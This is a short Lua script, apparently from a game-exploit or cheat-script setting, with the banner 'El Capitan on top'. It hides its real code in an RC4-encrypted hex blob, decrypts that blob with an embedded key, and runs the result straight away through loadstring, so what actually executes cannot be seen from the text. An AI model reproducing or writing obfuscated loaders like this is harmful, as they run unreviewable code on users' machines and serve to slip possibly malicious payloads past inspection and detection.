--[[ ⚓ El Capitan on top ]]
local k="6ed7c97a54f11e6f4734f77a72bdbe7496116eef69d6d4db602956f5b51f1fe0"
local d="d4a7f53d850003f0a4a15fdc78d6afc67d4f464a6593e5e6851d5dfa27d0ab197d922dec2bbb5c88fe86439c450f45c525cae8bdb68ebb4343f1e17a4172eb99494049db129093439db16d2cf670ebde7ecc2a4e1ce141c2bbfb199d4b3173b0478a2b101f785f97a7961bf44ac96f507a0435b3b9042620c876580df932a2d04b305a8e35e73a179f4c76e3d4990f4fd146d8b5eb9a7e660754fdb3d5bc838f43d95f8a16cf9380fd48f9429df421a53a0299da7d6f25da4294bc696d76fa6010217d1ef2ea3985e79006f530e6a25fffe92395c354b6c3a4e68f8fa309be4d3fb0f296714b077441d6b9b7d4080d0af583ab812c0c5377e0b826c179f6fa06d1a0c645bdfbcb763888a84ad324ec861b8f91351fa6f7280b78b6061f2e24a49bbdb9adfa42e57f95a231827195b8f6b35b116c15d291f4a09d4d03316f7033bfe0be0a2a50cacca1daae951f1df76561afec04f12eecb30c2ebd05689c683a5ef31be5c095d3f013c26724eadb11311675d6b932c1719275e2401db39bb395260b7641749b96195c11b768a861c16b54ba0324f3bbb877f318749980c2c04f7db8589825c1da5c09603b014d66587dca2e590aa44bb65aa86929868e4dc9163b9df7ee61deedea5fe4a0889ddf91ddb8396f56816c9bc2c2b162ba5a2c5bc2201a7bfff246acea6b4b6dc35d8762debbce68de5fabfd26a7ee298ebcf56f484fe21e78e916c9c65bf15e0a125548cd9e8625f946e684e3c004c5c5d4924c79bb37c462d9f5d8db5e9c936dfc017addd79fcb620f078150c02acc9f2cfbe5a9984c8b015781c15787465aed9df9d8ff3aa7ecb51a3493910c6e36d526bb740718b2f58f7a76169152c0a9ae70524b9ad5f828cb49665676b84f2b7cd9fa62541332c274a2845b95bf695f26bf515e88cfb5dfeeeedb7a9290677299e1d5a1a1a6e16049e8aeda4d0b3f7666543be08d"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
